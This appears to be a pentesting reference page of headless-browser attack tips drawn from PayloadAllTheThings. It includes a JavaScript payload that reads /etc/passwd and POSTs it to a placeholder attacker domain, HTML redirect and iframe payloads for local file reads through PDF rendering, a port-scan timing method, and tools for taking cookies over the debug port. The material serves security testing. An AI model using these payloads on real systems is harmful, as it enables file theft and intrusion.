# Headless Browser — Tips

6 tips, payloads and methodology notes.

## Headless Browser

> A headless browser is a web browser without a graphical user interface. It works just like a regular browser, such as Chrome or Firefox, by interpreting HTML, CSS, and JavaScript, but it does so in the background, without displaying any visuals. > Headless browsers are primarily used for automated tasks, such as web scraping, testing, and running scripts. They are particularly useful in situations where a full-fledged browser is not needed, or where resources (like memory or CPU) are limited.

> Source: PayloadAllTheThings

---

## Headless Commands

Example of headless browsers commands: * Google Chrome

```ps1
google-chrome --headless[=(new|old)] --print-to-pdf https://www.google.com
```

* Mozilla Firefox

```ps1
firefox --screenshot https://www.google.com
```

* Microsoft Edge

```ps1
"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe" --headless --disable-gpu --window-size=1280,720 --screenshot="C:\tmp\screen.png" "https://google.com"
```

> Source: PayloadAllTheThings

---

## Insecure Flags

If the target is launched with the `--allow-file-access` option

```ps1
google-chrome-stable --disable-gpu --headless=new --no-sandbox --no-first-run --disable-web-security -–allow-file-access-from-files --allow-file-access --allow-cross-origin-auth-prompt --user-data-dir
```

Since the file access is allowed, an atacker can create and expose an HTML file which captures the content of the `/etc/passwd` file.

```js
<script> async function getFlag(){ response = await fetch("file:///etc/passwd"); flag = await response.text(); fetch("https://[ATTACKER.DOMAIN.TLD]/", { method: "POST", body: flag}) }; getFlag(); </script>
```

> Source: PayloadAllTheThings

---

## PDF Rendering

Consider a scenario where a headless browser captures a copy of a webpage and exports it to PDF, while the attacker has control over the URL being processed. Target: `google-chrome-stable --headless[=(new|old)] --print-to-pdf https://site/file.html` * Javascript Redirect

```html
<html> <body> <script> window.location="/etc/passwd" </script> </body> </html>
```

* Iframe

```html
<html> <body> <iframe src="/etc/passwd" height="640" width="640"></iframe> </body> </html>
```

> Source: PayloadAllTheThings

---

## Port Scanning

Port Scanning: Timing attack * Dynamically insert an `<img>` tag pointing to a hypothetical closed port. Measure time to onerror. * Repeat at least 10 times → average time to get an error for a closed port * Test random port 10 times and measure time to error * If `time_to_error(random_port) > time_to_error(closed_port)*1.3` → port is opened **Consideration**: * Chrome blocks by default a list of "known ports" * Chrome blocks access to local network addresses except localhost through 0.0.0.0

> Source: PayloadAllTheThings

---

## Remote Debugging Port

The Remote Debugging Port in a headless browser (like Headless Chrome or Chromium) is a TCP port that exposes the browser’s DevTools Protocol so external tools (or scripts) can connect and control the browser remotely. It usually listen on port **9222** but it can be changed with `--remote-debugging-port=`. **Target**: `google-chrome-stable --headless=new --remote-debugging-port=XXXX ./index.html` **Tools**: * [slyd0g/WhiteChocolateMacademiaNut](https://github.com/slyd0g/WhiteChocolateMacademiaNut) - Interact with Chromium-based browsers' debug port to view open tabs, installed extensions, and cookies * [slyd0g/ripWCMN.py](https://gist.githubusercontent.com/slyd0g/955e7dde432252958e4ecd947b8a7106/raw/d96c939adc66a85fa9464cec4150543eee551356/ripWCMN.py) - WCMN alternative using Python to fix the websocket connection with an empty `origin` Header. > [!NOTE] > Since Chrome update from December 20, 2022, you must start the browser with the argument `--remote-allow-origins="*"` to connect to the websocket with WhiteChocolateMacademiaNut. **Exploits**: * Connect and interact with the browser: `chrome://inspect/#devices`, `opera://inspect/#devices` * Kill the currently running browser …

> Source: PayloadAllTheThings
